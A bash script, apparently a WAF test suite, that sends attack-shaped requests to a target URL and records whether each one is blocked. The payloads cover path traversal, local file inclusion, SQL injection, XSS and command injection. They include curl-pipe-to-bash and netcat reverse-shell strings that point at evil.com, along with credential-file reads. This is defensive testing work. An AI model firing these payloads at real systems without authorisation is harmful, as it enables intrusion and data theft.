#!/opt/homebrew/bin/bash
# =============================================================================
#  WAF Security Test Suite — Comprehensive Vulnerability Scanner
# =============================================================================
#  Requires bash 4+ (associative arrays). macOS ships bash 3.2 — use Homebrew:
#    brew install bash  →  /opt/homebrew/bin/bash
#
#  Usage:
#    ./waf_scanner.sh <target_url> [options]
#
#  Examples:
#    ./waf_scanner.sh https://example.com
#    ./waf_scanner.sh https://example.com --report html
#    ./waf_scanner.sh https://example.com --report markdown
#    ./waf_scanner.sh https://example.com --delay 0.1-1.0
#    ./waf_scanner.sh https://example.com --payloads custom.txt -v
#    ./waf_scanner.sh https://example.com --report html --delay 1.0-3.0 -v
#
#  Options:
#    --report <html|markdown|md>   Generate report file (in addition to terminal + CSV)
#    --delay <min-max|fixed>       Delay between requests in seconds (default: 0.5-4.0 random)
#                                  Use "0" for no delay, "1.5" for fixed, "0.5-4.0" for range
#    --payloads <file>             Load additional test vectors from file (one path per line)
#    --timeout <seconds>           Request timeout (default: 10)
#    --body-size <bytes>           Response body capture size (default: 512)
#    -v, --verbose                 Show response headers on failures
#    -q, --quiet                   Summary only, no per-test output
#    -h, --help                    Show this help
#
#  Output:
#    Terminal:  Color-coded per-test results + summary
#    CSV:       waf_scan_<timestamp>.csv  (always generated)
#    HTML:      waf_report_<timestamp>.html  (if --report html)
#    Markdown:  waf_report_<timestamp>.md    (if --report markdown)
#
# =============================================================================

set -euo pipefail

# ─── Bash version check ─────────────────────────────────────────────────────
if (( BASH_VERSINFO[0] < 4 )); then
    echo "ERROR: This script requires bash 4+ (you have ${BASH_VERSION})."
    echo ""
    echo "On macOS, Apple ships bash 3.2. Fix with:"
    echo "  brew install bash"
    echo "Then run:  /opt/homebrew/bin/bash $0 $*"
    echo "Or:        bash $0 $*   (if Homebrew bash is first in PATH)"
    exit 1
fi

# ─── Defaults ────────────────────────────────────────────────────────────────
TIMEOUT=10
BODY_SIZE=512
DELAY_MIN=0.5
DELAY_MAX=4.0
VERBOSE=0
QUIET=0
REPORT_FORMAT=""
CUSTOM_PAYLOADS=""
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
CSV_FILE="waf_scan_${TIMESTAMP}.csv"

# ─── Counters ────────────────────────────────────────────────────────────────
TOTAL=0
BLOCKED=0
REJECTED=0
ACCESSIBLE=0
NOT_FOUND=0
ERRORED=0
TIMED_OUT=0
PASS=0
FAIL=0
declare -A CATEGORY_TOTAL
declare -A CATEGORY_PASS
declare -A CATEGORY_FAIL

# ─── Colors ──────────────────────────────────────────────────────────────────
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
BOLD='\033[1m'
DIM='\033[2m'
NC='\033[0m'

# ─── Usage ───────────────────────────────────────────────────────────────────
usage() {
    sed -n '/^#  Usage:/,/^# =====/p' "$0" | grep -v '====' | sed 's/^#//'
    exit 0
}

# ─── Argument parsing ───────────────────────────────────────────────────────
[[ $# -lt 1 ]] && { echo "Error: target URL required"; usage; }

TARGET="${1}"
shift

while [[ $# -gt 0 ]]; do
    case "$1" in
        --report)
            REPORT_FORMAT="${2:?--report requires html or markdown}"
            shift 2 ;;
        --delay)
            delay_arg="${2:?--delay requires value}"
            if [[ "$delay_arg" == "0" ]]; then
                DELAY_MIN=0; DELAY_MAX=0
            elif [[ "$delay_arg" =~ ^[0-9.]+\-[0-9.]+$ ]]; then
                DELAY_MIN="${delay_arg%-*}"
                DELAY_MAX="${delay_arg#*-}"
            else
                DELAY_MIN="$delay_arg"; DELAY_MAX="$delay_arg"
            fi
            shift 2 ;;
        --payloads)
            CUSTOM_PAYLOADS="${2:?--payloads requires filename}"
            [[ -f "$CUSTOM_PAYLOADS" ]] || { echo "Error: payload file '$CUSTOM_PAYLOADS' not found"; exit 1; }
            shift 2 ;;
        --timeout)
            TIMEOUT="${2:?--timeout requires seconds}"; shift 2 ;;
        --body-size)
            BODY_SIZE="${2:?--body-size requires bytes}"; shift 2 ;;
        -v|--verbose)
            VERBOSE=1; shift ;;
        -q|--quiet)
            QUIET=1; shift ;;
        -h|--help)
            usage ;;
        *)
            echo "Unknown option: $1"; usage ;;
    esac
done

TARGET="${TARGET%/}"

# ─── Helper: random delay ───────────────────────────────────────────────────
do_delay() {
    if (( $(echo "$DELAY_MAX > 0" | bc -l) )); then
        local delay
        delay=$(awk -v min="$DELAY_MIN" -v max="$DELAY_MAX" 'BEGIN{srand(); printf "%.2f", min+rand()*(max-min)}')
        sleep "$delay"
    fi
}

# ─── Helper: classify HTTP response ─────────────────────────────────────────
classify_response() {
    local code="$1"
    case "$code" in
        403)       echo "BLOCKED" ;;
        400|405|501) echo "REJECTED" ;;
        200|201|301|302|304) echo "ACCESSIBLE" ;;
        404)       echo "NOT_FOUND" ;;
        000)       echo "TIMEOUT" ;;
        5[0-9][0-9]) echo "ERROR" ;;
        *)         echo "OTHER:${code}" ;;
    esac
}

# ─── Helper: print section headers ──────────────────────────────────────────
print_header() {
    [[ $QUIET -eq 1 ]] && return
    echo ""
    echo -e "${BOLD}${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo -e "${BOLD}${CYAN}  $1${NC}"
    echo -e "${BOLD}${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
}

print_section() {
    [[ $QUIET -eq 1 ]] && return
    echo ""
    echo -e "${BOLD}${YELLOW}  ── $1 ──${NC}"
}

# ─── Core: send request and evaluate ────────────────────────────────────────
# send_test <path> <expected:block|allow> <description> <category> [method] [extra_curl_args...]
send_test() {
    local path="$1"
    local expect="$2"
    local desc="$3"
    local category="$4"
    local method="${5:-GET}"
    shift 4; shift || true
    local extra_args=("$@")

    local url="${TARGET}${path}"
    TOTAL=$((TOTAL + 1))
    CATEGORY_TOTAL[$category]=$(( ${CATEGORY_TOTAL[$category]:-0} + 1 ))

    do_delay

    # Temporary file for response body + headers
    local tmp_body tmp_headers
    tmp_body=$(mktemp)
    tmp_headers=$(mktemp)

    local start_time end_time elapsed
    start_time=$(date +%s%N 2>/dev/null || date +%s)

    local http_code
    http_code=$(curl -s -o "$tmp_body" -D "$tmp_headers" -w "%{http_code}" \
        --path-as-is \
        --max-time "$TIMEOUT" \
        -X "$method" \
        -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
        "${extra_args[@]}" \
        "$url" 2>/dev/null || echo "000")

    end_time=$(date +%s%N 2>/dev/null || date +%s)

    # Calculate response time in ms
    if [[ "$start_time" =~ ^[0-9]{10,}$ ]]; then
        elapsed=$(( (end_time - start_time) / 1000000 ))
    else
        elapsed=$(( (end_time - start_time) * 1000 ))
    fi

    # Capture body snippet (first N bytes)
    local body_snippet
    body_snippet=$(head -c "$BODY_SIZE" "$tmp_body" 2>/dev/null | tr '\n\r' '  ' | sed 's/[^[:print:]]//g' | head -c "$BODY_SIZE")

    # Classify response
    local classification
    classification=$(classify_response "$http_code")

    # Update counters
    case "$classification" in
        BLOCKED)    BLOCKED=$((BLOCKED + 1)) ;;
        REJECTED)   REJECTED=$((REJECTED + 1)) ;;
        ACCESSIBLE) ACCESSIBLE=$((ACCESSIBLE + 1)) ;;
        NOT_FOUND)  NOT_FOUND=$((NOT_FOUND + 1)) ;;
        TIMEOUT)    TIMED_OUT=$((TIMED_OUT + 1)) ;;
        ERROR)      ERRORED=$((ERRORED + 1)) ;;
    esac

    # Determine pass/fail
    local result=""
    local is_blocked="no"
    [[ "$http_code" == "403" ]] && is_blocked="yes"

    if [[ "$expect" == "block" && "$is_blocked" == "yes" ]]; then
        result="PASS"; PASS=$((PASS + 1))
        CATEGORY_PASS[$category]=$(( ${CATEGORY_PASS[$category]:-0} + 1 ))
    elif [[ "$expect" == "allow" && "$is_blocked" == "no" ]]; then
        result="PASS"; PASS=$((PASS + 1))
        CATEGORY_PASS[$category]=$(( ${CATEGORY_PASS[$category]:-0} + 1 ))
    else
        result="FAIL"; FAIL=$((FAIL + 1))
        CATEGORY_FAIL[$category]=$(( ${CATEGORY_FAIL[$category]:-0} + 1 ))
    fi

    # Terminal output
    if [[ $QUIET -eq 0 ]]; then
        local color_code icon detail_msg
        if [[ "$result" == "PASS" ]]; then
            icon="✓"; color_code="$GREEN"
        else
            icon="✗"; color_code="$RED"
        fi

        if [[ "$expect" == "block" && "$result" == "FAIL" ]]; then
            detail_msg=" ${RED}← NOT BLOCKED (${classification})${NC}"
        elif [[ "$expect" == "allow" && "$result" == "FAIL" ]]; then
            detail_msg=" ${RED}← FALSE POSITIVE (403 blocked!)${NC}"
        else
            detail_msg=""
        fi

        echo -e "    ${color_code}${icon} ${result}${NC} [${BOLD}${http_code}${NC}] ${DIM}${elapsed}ms${NC} ${desc}${detail_msg}"

        # Verbose: show headers on failure
        if [[ $VERBOSE -eq 1 && "$result" == "FAIL" ]]; then
            echo -e "      ${DIM}Path: ${path}${NC}"
            echo -e "      ${DIM}Body: ${body_snippet:0:200}${NC}"
            echo -e "      ${DIM}Headers:${NC}"
            head -10 "$tmp_headers" 2>/dev/null | sed 's/^/        /' | head -5
        fi
    fi

    # CSV output (always)
    # Escape double quotes in body snippet for CSV
    local csv_body="${body_snippet//\"/\"\"}"
    echo "\"${category}\",\"${desc}\",\"${expect}\",\"${http_code}\",\"${classification}\",\"${is_blocked}\",\"${result}\",\"${elapsed}\",\"${method}\",\"${path}\",\"${csv_body:0:200}\"" >> "$CSV_FILE"

    rm -f "$tmp_body" "$tmp_headers"
}

# ─── Phase 0: WAF Fingerprinting ────────────────────────────────────────────
waf_fingerprint() {
    print_header "PHASE 0: WAF FINGERPRINTING"

    local tmp_headers
    tmp_headers=$(mktemp)

    curl -s -o /dev/null -D "$tmp_headers" --max-time "$TIMEOUT" \
        -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
        "${TARGET}/" 2>/dev/null || true

    local waf_detected=""

    # Check known WAF headers
    if grep -qi "cf-ray\|cloudflare" "$tmp_headers" 2>/dev/null; then
        waf_detected="Cloudflare"
    elif grep -qi "x-amzn-waf\|x-amzn-requestid\|aws" "$tmp_headers" 2>/dev/null; then
        waf_detected="AWS WAF"
    elif grep -qi "x-sucuri" "$tmp_headers" 2>/dev/null; then
        waf_detected="Sucuri"
    elif grep -qi "x-cdn.*imperva\|incap_ses\|x-iinfo" "$tmp_headers" 2>/dev/null; then
        waf_detected="Imperva/Incapsula"
    elif grep -qi "akamai\|x-akamai" "$tmp_headers" 2>/dev/null; then
        waf_detected="Akamai"
    elif grep -qi "x-azure-ref\|azure" "$tmp_headers" 2>/dev/null; then
        waf_detected="Azure WAF"
    elif grep -qi "server:.*nginx" "$tmp_headers" 2>/dev/null; then
        waf_detected="NGINX (possible ModSecurity)"
    elif grep -qi "server:.*apache" "$tmp_headers" 2>/dev/null; then
        waf_detected="Apache (possible ModSecurity)"
    elif grep -qi "x-powered-by\|x-aspnet" "$tmp_headers" 2>/dev/null; then
        waf_detected="IIS/.NET"
    fi

    if [[ $QUIET -eq 0 ]]; then
        if [[ -n "$waf_detected" ]]; then
            echo -e "    ${GREEN}Detected: ${BOLD}${waf_detected}${NC}"
        else
            echo -e "    ${YELLOW}No known WAF signature detected in headers${NC}"
        fi
        echo -e "    ${DIM}Response headers:${NC}"
        grep -iE "^(server|x-powered|x-cdn|x-amzn|cf-|x-sucuri|x-iinfo|x-azure|x-frame|x-content|strict-transport|content-security)" "$tmp_headers" 2>/dev/null | sed 's/^/      /' || echo "      (none matched)"
    fi

    echo "\"fingerprint\",\"WAF Detection\",\"info\",\"\",\"${waf_detected:-none}\",\"\",\"INFO\",\"\",\"GET\",\"/\",\"\"" >> "$CSV_FILE"
    rm -f "$tmp_headers"

    WAF_DETECTED="${waf_detected:-unknown}"
}

# ─── Phase 0b: Baseline Detection ───────────────────────────────────────────
declare -a BASELINE_CODES=()
declare -a BASELINE_TIMES=()
BASELINE_AVG_TIME=0

baseline_detect() {
    print_header "PHASE 0: BASELINE DETECTION"

    local paths=("/" "/index.html" "/favicon.ico" "/robots.txt" "/api/v1/nonexistent-path-xyzzy")
    local total_time=0
    local count=0

    for p in "${paths[@]}"; do
        do_delay
        local start_time end_time elapsed code
        start_time=$(date +%s%N 2>/dev/null || date +%s)

        code=$(curl -s -o /dev/null -w "%{http_code}" --max-time "$TIMEOUT" \
            --path-as-is \
            -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
            "${TARGET}${p}" 2>/dev/null || echo "000")

        end_time=$(date +%s%N 2>/dev/null || date +%s)
        if [[ "$start_time" =~ ^[0-9]{10,}$ ]]; then
            elapsed=$(( (end_time - start_time) / 1000000 ))
        else
            elapsed=$(( (end_time - start_time) * 1000 ))
        fi

        BASELINE_CODES+=("$code")
        BASELINE_TIMES+=("$elapsed")
        total_time=$((total_time + elapsed))
        count=$((count + 1))

        [[ $QUIET -eq 0 ]] && echo -e "    ${DIM}Baseline: ${p} → ${code} (${elapsed}ms)${NC}"
    done

    BASELINE_AVG_TIME=$((total_time / count))
    [[ $QUIET -eq 0 ]] && echo -e "    ${CYAN}Average baseline response time: ${BOLD}${BASELINE_AVG_TIME}ms${NC}"
}

# =============================================================================
#  TEST VECTORS
# =============================================================================

run_path_traversal_tests() {
    print_header "PATH TRAVERSAL"

    print_section "Basic dot-dot sequences"
    send_test "/../../../proc/self/environ" "block" \
        "Literal /../../../proc/self/environ" "traversal"
    send_test "/app/../../../var/log/access.log" "block" \
        "Traversal to access log" "traversal"
    send_test "/static/..../WEB-INF/web.xml" "block" \
        "Quad-dot to WEB-INF" "traversal"
    send_test "/assets/../../../Windows/win.ini" "block" \
        "Windows win.ini traversal" "traversal"
    send_test "/files/../../../../conf/application.properties" "block" \
        "Spring config traversal" "traversal"

    print_section "Single URL-encoded (%2e)"
    send_test "/app/%2e%2e/%2e%2e/proc/self/environ" "block" \
        "%2e%2e encoded traversal" "traversal-encoded"
    send_test "/app/%2e%2e%2fvar%2flog%2faccess.log" "block" \
        "%2e%2e with encoded slashes" "traversal-encoded"
    send_test "/app/%2e%2e%5cWindows%5cwin.ini" "block" \
        "%2e%2e with encoded backslash %5c" "traversal-encoded"

    print_section "Double URL-encoded (%252e)"
    send_test "/app/%252e%252e/%252e%252e/proc/self/environ" "block" \
        "Double-encoded %252e%252e" "traversal-double"
    send_test "/app/%252e%252e%252fvar%252flog%252faccess.log" "block" \
        "Double-encoded dots AND slashes" "traversal-double"

    print_section "Mixed encoding (literal + encoded)"
    send_test "/app/%2e./var/log/access.log" "block" \
        "Mixed: %2e + literal dot" "traversal-mixed"
    send_test "/app/.%2e/.%2e/proc/self/environ" "block" \
        "Mixed: literal dot + %2e" "traversal-mixed"
    send_test "/app/..%2f..%2fvar%2flog%2faccess.log" "block" \
        "Literal dots + encoded slash" "traversal-mixed"

    print_section "UTF-8 overlong encoding"
    send_test "/app/%c0%ae%c0%ae/%c0%ae%c0%ae/proc/self/environ" "block" \
        "Overlong %c0%ae (Tomcat/IIS classic)" "traversal-overlong"

    print_section "Null byte injection"
    send_test "/app/..%00/proc/self/environ" "block" \
        "Null byte after traversal" "traversal-null"
    send_test "/app/%00../proc/self/environ" "block" \
        "Null byte before traversal" "traversal-null"
    send_test "/uploads/shell.php%00.jpg" "block" \
        "Null byte extension bypass" "traversal-null"

    print_section "Backslash variants (IIS/Windows)"
    send_test '/app/..\..\Windows\win.ini' "block" \
        "Literal backslash traversal" "traversal-backslash"
    send_test "/app/..%5c..%5cWindows%5cwin.ini" "block" \
        "Encoded backslash %5c traversal" "traversal-backslash"

    print_section "Path confusion / format override"
    send_test "/api/users.json/.json" "block" \
        "Double .json extension confusion" "path-confusion"
    send_test "/api/.json/" "block" \
        "Bare .json path segment" "path-confusion"

    print_section "False positives — MUST NOT block"
    send_test "/api/v1/users" "allow" \
        "Normal API path" "traversal-fp"
    send_test "/app/config.json" "allow" \
        "Normal .json endpoint" "traversal-fp"
    send_test "/files/report..final.pdf" "allow" \
        "Double dot in filename (not traversal)" "traversal-fp"
    send_test "/api/v2/data" "allow" \
        "Normal path" "traversal-fp"
    send_test "/products/item-123" "allow" \
        "Normal product path" "traversal-fp"
}

run_lfi_tests() {
    print_header "LOCAL FILE INCLUSION (LFI)"

    print_section "PHP wrapper abuse"
    send_test "/?page=php://filter/convert.base64-encode/resource=index" "block" \
        "php://filter base64 wrapper" "lfi-wrapper"
    send_test "/?page=php://input" "block" \
        "php://input wrapper" "lfi-wrapper"
    send_test "/?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VU" "block" \
        "data:// URI with base64 payload" "lfi-wrapper"
    send_test "/?page=expect://id" "block" \
        "expect:// wrapper (RCE)" "lfi-wrapper"
    send_test "/?page=zip://uploads/shell.zip%23shell" "block" \
        "zip:// archive inclusion" "lfi-wrapper"
    send_test "/?lang=php://filter/read=convert.base64-encode/resource=/proc/self/environ" "block" \
        "php://filter to proc environ" "lfi-wrapper"

    print_section "Proc filesystem"
    send_test "/?file=/proc/self/environ" "block" \
        "/proc/self/environ (env vars)" "lfi-proc"
    send_test "/?file=/proc/self/cmdline" "block" \
        "/proc/self/cmdline (process args)" "lfi-proc"
    send_test "/?file=/proc/version" "block" \
        "/proc/version (kernel info)" "lfi-proc"
    send_test "/?file=/proc/net/tcp" "block" \
        "/proc/net/tcp (open connections)" "lfi-proc"
    send_test "/?page=/proc/self/fd/0" "block" \
        "/proc/self/fd/0 (file descriptors)" "lfi-proc"

    print_section "Log poisoning paths"
    send_test "/?file=/var/log/apache2/access.log" "block" \
        "Apache access log inclusion" "lfi-log"
    send_test "/?file=/var/log/nginx/error.log" "block" \
        "NGINX error log inclusion" "lfi-log"
    send_test "/?page=/var/log/mail.log" "block" \
        "Mail log inclusion" "lfi-log"
    send_test "/?file=/var/log/auth.log" "block" \
        "Auth log (SSH brute force pivot)" "lfi-log"

    print_section "Sensitive config files"
    send_test "/?file=/WEB-INF/web.xml" "block" \
        "Java WEB-INF config" "lfi-config"
    send_test "/?page=/application.properties" "block" \
        "Spring Boot config" "lfi-config"
    send_test "/?file=./config/database.yml" "block" \
        "Rails database config" "lfi-config"
    send_test "/?file=.env" "block" \
        "Dotenv file" "lfi-config"
    send_test "/?file=/Windows/win.ini" "block" \
        "Windows ini" "lfi-config"

    print_section "Double encoding in LFI"
    send_test "/?file=%252e%252e%252fproc%252fself%252fenviron" "block" \
        "Double-encoded /proc/self/environ" "lfi-encoded"
    send_test "/?file=....//....//proc/self/environ" "block" \
        "Dot-dot-slash doubling bypass" "lfi-encoded"
    send_test "/?file=..%252f..%252fproc/self/environ" "block" \
        "Mixed double-encoded traversal" "lfi-encoded"

    print_section "False positives — MUST NOT block"
    send_test "/?page=about" "allow" \
        "Normal page parameter" "lfi-fp"
    send_test "/?file=brochure.pdf" "allow" \
        "Normal file parameter" "lfi-fp"
    send_test "/?lang=en" "allow" \
        "Normal language parameter" "lfi-fp"
    send_test "/api/v1/files?type=report" "allow" \
        "Normal file API call" "lfi-fp"
}

run_sqli_tests() {
    print_header "SQL INJECTION (SQLi)"

    print_section "Classic authentication bypass"
    send_test "/?id=1'%20OR%20'1'='1" "block" \
        "Classic OR 1=1 (single quote)" "sqli-classic"
    send_test "/?id=1%22%20OR%20%221%22=%221" "block" \
        "Classic OR 1=1 (double quote)" "sqli-classic"
    send_test "/?user=admin'--" "block" \
        "Comment truncation (--)" "sqli-classic"
    send_test "/?user=admin'%23" "block" \
        "Comment truncation (#)" "sqli-classic"
    send_test "/?id=1;%20DROP%20TABLE%20users--" "block" \
        "Stacked query: DROP TABLE" "sqli-classic"
    send_test "/?id=1'%20OR%201=1--" "block" \
        "Numeric OR 1=1" "sqli-classic"

    print_section "UNION-based extraction"
    send_test "/?id=1%20UNION%20SELECT%20NULL,NULL,NULL--" "block" \
        "UNION SELECT column count probe" "sqli-union"
    send_test "/?id=1%20UNION%20ALL%20SELECT%201,username,password%20FROM%20users--" "block" \
        "UNION SELECT credentials" "sqli-union"
    send_test "/?id=1%20UNION%20SELECT%20table_name,NULL%20FROM%20information_schema.tables--" "block" \
        "UNION information_schema dump" "sqli-union"
    send_test "/?id=1%20uNiOn%20SeLeCt%20NULL--" "block" \
        "Mixed-case UNION bypass" "sqli-union"
    send_test "/?id=1%20%55NION%20%53ELECT%20NULL--" "block" \
        "Hex-encoded UNION SELECT keywords" "sqli-union"

    print_section "Blind SQLi (boolean + time-based)"
    send_test "/?id=1%20AND%201=1" "block" \
        "Boolean blind: AND 1=1" "sqli-blind"
    send_test "/?id=1%20AND%201=2" "block" \
        "Boolean blind: AND 1=2" "sqli-blind"
    send_test "/?id=1%20AND%20SLEEP(5)--" "block" \
        "Time-based: SLEEP(5) MySQL" "sqli-blind"
    send_test "/?id=1%3BWAITFOR%20DELAY%20'0:0:5'--" "block" \
        "Time-based: WAITFOR DELAY MSSQL" "sqli-blind"
    send_test "/?id=1%20AND%20BENCHMARK(5000000,SHA1('test'))--" "block" \
        "Time-based: BENCHMARK MySQL" "sqli-blind"
    send_test "/?id=1%20AND%20(SELECT%20pg_sleep(5))--" "block" \
        "Time-based: pg_sleep PostgreSQL" "sqli-blind"

    print_section "Comment & whitespace bypass"
    send_test "/?id=1%27%20/*!50000OR*/1=1--" "block" \
        "MySQL versioned comment bypass" "sqli-bypass"
    send_test "/?id=1'/**/OR/**/1=1--" "block" \
        "Inline comment whitespace bypass" "sqli-bypass"
    send_test "/?id=1'%0aOR%0a1=1--" "block" \
        "Newline whitespace bypass" "sqli-bypass"
    send_test "/?id=1'%09OR%091=1--" "block" \
        "Tab whitespace bypass" "sqli-bypass"
    send_test "/?id=1%27%20oR%201%3D1%20%2D%2D" "block" \
        "Full URL-encoded SQLi" "sqli-bypass"

    print_section "Error-based extraction"
    send_test "/?id=1%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,(SELECT%20version())))--" "block" \
        "EXTRACTVALUE error-based MySQL" "sqli-error"
    send_test "/?id=1%20AND%20UPDATEXML(1,CONCAT(0x7e,(SELECT%20user())),1)--" "block" \
        "UPDATEXML error-based MySQL" "sqli-error"
    send_test "/?id=1%20AND%201=CONVERT(int,(SELECT%20@@version))--" "block" \
        "CONVERT error-based MSSQL" "sqli-error"

    print_section "False positives — MUST NOT block"
    send_test "/?id=123" "allow" \
        "Normal numeric parameter" "sqli-fp"
    send_test "/?search=john%20doe" "allow" \
        "Normal search with space" "sqli-fp"
    send_test "/?q=what's%20new" "allow" \
        "Apostrophe in normal search" "sqli-fp"
    send_test "/?title=user's%20guide" "allow" \
        "Possessive in normal text" "sqli-fp"
    send_test "/api/v1/orders?status=completed" "allow" \
        "Normal API filter" "sqli-fp"
}

run_xss_tests() {
    print_header "CROSS-SITE SCRIPTING (XSS)"

    print_section "Basic reflected XSS"
    send_test "/?q=%3Cscript%3Ealert(1)%3C/script%3E" "block" \
        "Classic <script>alert(1)</script>" "xss-basic"
    send_test "/?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E" "block" \
        "Cookie stealing script tag" "xss-basic"
    send_test "/?q=%3Cscript%20src=https://evil.com/x.js%3E%3C/script%3E" "block" \
        "External script inclusion" "xss-basic"
    send_test "/?name=%3Cimg%20src=x%20onerror=alert(1)%3E" "block" \
        "IMG onerror handler" "xss-basic"
    send_test "/?q=%3Csvg%20onload=alert(1)%3E" "block" \
        "SVG onload handler" "xss-basic"
    send_test "/?q=%3Cbody%20onload=alert(1)%3E" "block" \
        "BODY onload handler" "xss-basic"

    print_section "Event handler variations"
    send_test "/?q=%3Cdiv%20onmouseover=alert(1)%3Etest%3C/div%3E" "block" \
        "onmouseover event" "xss-events"
    send_test "/?q=%3Cinput%20onfocus=alert(1)%20autofocus%3E" "block" \
        "onfocus with autofocus (auto-trigger)" "xss-events"
    send_test "/?q=%3Cdetails%20open%20ontoggle=alert(1)%3E" "block" \
        "ontoggle on details element" "xss-events"
    send_test "/?q=%3Cmarquee%20onstart=alert(1)%3E" "block" \
        "marquee onstart handler" "xss-events"
    send_test "/?q=%3Cvideo%20src=x%20onerror=alert(1)%3E" "block" \
        "video onerror handler" "xss-events"

    print_section "Encoding bypass"
    send_test "/?q=%253Cscript%253Ealert(1)%253C/script%253E" "block" \
        "Double-encoded <script>" "xss-encoded"
    send_test "/?q=%3CsCrIpT%3Ealert(1)%3C/sCrIpT%3E" "block" \
        "Mixed-case script tag" "xss-encoded"
    send_test "/?q=%3Cscript%0A%3Ealert(1)%3C/script%3E" "block" \
        "Newline in tag bypass" "xss-encoded"
    send_test "/?q=%3Cscr%00ipt%3Ealert(1)%3C/scr%00ipt%3E" "block" \
        "Null byte in tag" "xss-encoded"

    print_section "JavaScript protocol & schemes"
    send_test "/?url=javascript:alert(1)" "block" \
        "javascript: protocol" "xss-protocol"
    send_test "/?url=javascript:alert(document.cookie)" "block" \
        "javascript: cookie steal" "xss-protocol"
    send_test "/?url=JaVaScRiPt:alert(1)" "block" \
        "Mixed-case javascript:" "xss-protocol"
    send_test "/?url=data:text/html,%3Cscript%3Ealert(1)%3C/script%3E" "block" \
        "data: URI with script" "xss-protocol"
    send_test "/?url=vbscript:MsgBox(1)" "block" \
        "vbscript: protocol (IE)" "xss-protocol"

    print_section "Polyglot & advanced payloads"
    send_test "/?q='-alert(1)-'" "block" \
        "JS context breakout" "xss-advanced"
    send_test "/?q=\"%3E%3Cscript%3Ealert(1)%3C/script%3E" "block" \
        "Attribute escape + script inject" "xss-advanced"
    send_test "/?q=%3C/title%3E%3Cscript%3Ealert(1)%3C/script%3E" "block" \
        "Title tag breakout" "xss-advanced"
    send_test "/?q=%3C/textarea%3E%3Cscript%3Ealert(1)%3C/script%3E" "block" \
        "Textarea breakout" "xss-advanced"
    send_test "/?q={{constructor.constructor('alert(1)')()} }" "block" \
        "Angular/template injection" "xss-advanced"

    print_section "False positives — MUST NOT block"
    send_test "/?q=hello%20world" "allow" \
        "Normal text search" "xss-fp"
    send_test "/?q=price%20%3C%2050" "allow" \
        "Less-than in numeric context" "xss-fp"
    send_test "/?q=john%26sons" "allow" \
        "Ampersand in normal text" "xss-fp"
    send_test "/?title=Tom%20%26%20Jerry" "allow" \
        "Ampersand in name" "xss-fp"
    send_test "/api/v1/search?q=react%20components" "allow" \
        "Normal search with tech terms" "xss-fp"
}

run_cmdi_tests() {
    print_header "COMMAND INJECTION (CMDi)"

    print_section "Pipe & semicolon chaining"
    send_test "/?host=127.0.0.1%7Cid" "block" \
        "Pipe to id command" "cmdi-chain"
    send_test "/?host=127.0.0.1%3Bwhoami" "block" \
        "Semicolon chaining: whoami" "cmdi-chain"
    send_test "/?host=127.0.0.1%26%26cat%20/proc/self/environ" "block" \
        "AND chaining: cat environ" "cmdi-chain"
    send_test "/?host=127.0.0.1%7C%7Ccurl%20evil.com" "block" \
        "OR chaining: curl exfil" "cmdi-chain"

    print_section "Backtick and \$() substitution"
    send_test "/?host=%60id%60" "block" \
        "Backtick command substitution" "cmdi-subst"
    send_test "/?host=%24(id)" "block" \
        "\$(id) substitution" "cmdi-subst"
    send_test "/?host=%24(whoami)" "block" \
        "\$(whoami) substitution" "cmdi-subst"
    send_test "/?host=%24(cat%20/proc/self/environ)" "block" \
        "\$(cat /proc/self/environ)" "cmdi-subst"
    send_test "/?file=%60wget%20evil.com/shell.sh%60" "block" \
        "Backtick wget download" "cmdi-subst"

    print_section "Newline injection"
    send_test "/?host=127.0.0.1%0aid" "block" \
        "Newline (%0a) + id" "cmdi-newline"
    send_test "/?host=127.0.0.1%0d%0awhoami" "block" \
        "CRLF (%0d%0a) + whoami" "cmdi-newline"
    send_test "/?host=127.0.0.1%0a%0dcat%20/proc/version" "block" \
        "LFCR + cat version" "cmdi-newline"

    print_section "Encoded & obfuscated"
    send_test "/?host=127.0.0.1%7C+/b??/c?t+/proc/self/environ" "block" \
        "Glob pattern evasion (/b??/c?t)" "cmdi-obfuscated"
    send_test "/?cmd=w%00hoami" "block" \
        "Null byte in command" "cmdi-obfuscated"
    send_test "/?host=127.0.0.1;+%2Fusr%2Fbin%2Fid" "block" \
        "Full path command execution" "cmdi-obfuscated"
    send_test "/?host=%24%7BIFS%7Did" "block" \
        "\${IFS} whitespace bypass" "cmdi-obfuscated"
    send_test "/?host=127.0.0.1;a]b]c]d=whoami" "block" \
        "Bracket obfuscation" "cmdi-obfuscated"

    print_section "Common dangerous commands"
    send_test "/?cmd=curl%20http://evil.com/shell.sh%7Cbash" "block" \
        "curl pipe to bash (classic RCE)" "cmdi-dangerous"
    send_test "/?cmd=wget%20http://evil.com/backdoor%20-O%20/tmp/bd" "block" \
        "wget download backdoor" "cmdi-dangerous"
    send_test "/?cmd=nc%20-e%20/bin/sh%20evil.com%204444" "block" \
        "Netcat reverse shell" "cmdi-dangerous"
    send_test "/?cmd=python%20-c%20'import%20os;os.system(\"id\")'" "block" \
        "Python system() execution" "cmdi-dangerous"
    send_test "/?cmd=perl%20-e%20'exec(\"/bin/sh\")'" "block" \
        "Perl exec shell" "cmdi-dangerous"

    print_section "False positives — MUST NOT block"
    send_test "/?host=192.168.1.1" "allow" \
        "Normal IP address" "cmdi-fp"
    send_test "/?host=example.com" "allow" \
        "Normal hostname" "cmdi-fp"
    send_test "/?cmd=list" "allow" \
        "Normal command parameter" "cmdi-fp"
    send_test "/?q=hello%20world%20%26%20goodbye" "allow" \
        "Ampersand in normal text" "cmdi-fp"
    send_test "/api/v1/ping?target=google.com" "allow" \
        "Normal ping target" "cmdi-fp"
}

run_sensitive_endpoint_tests() {
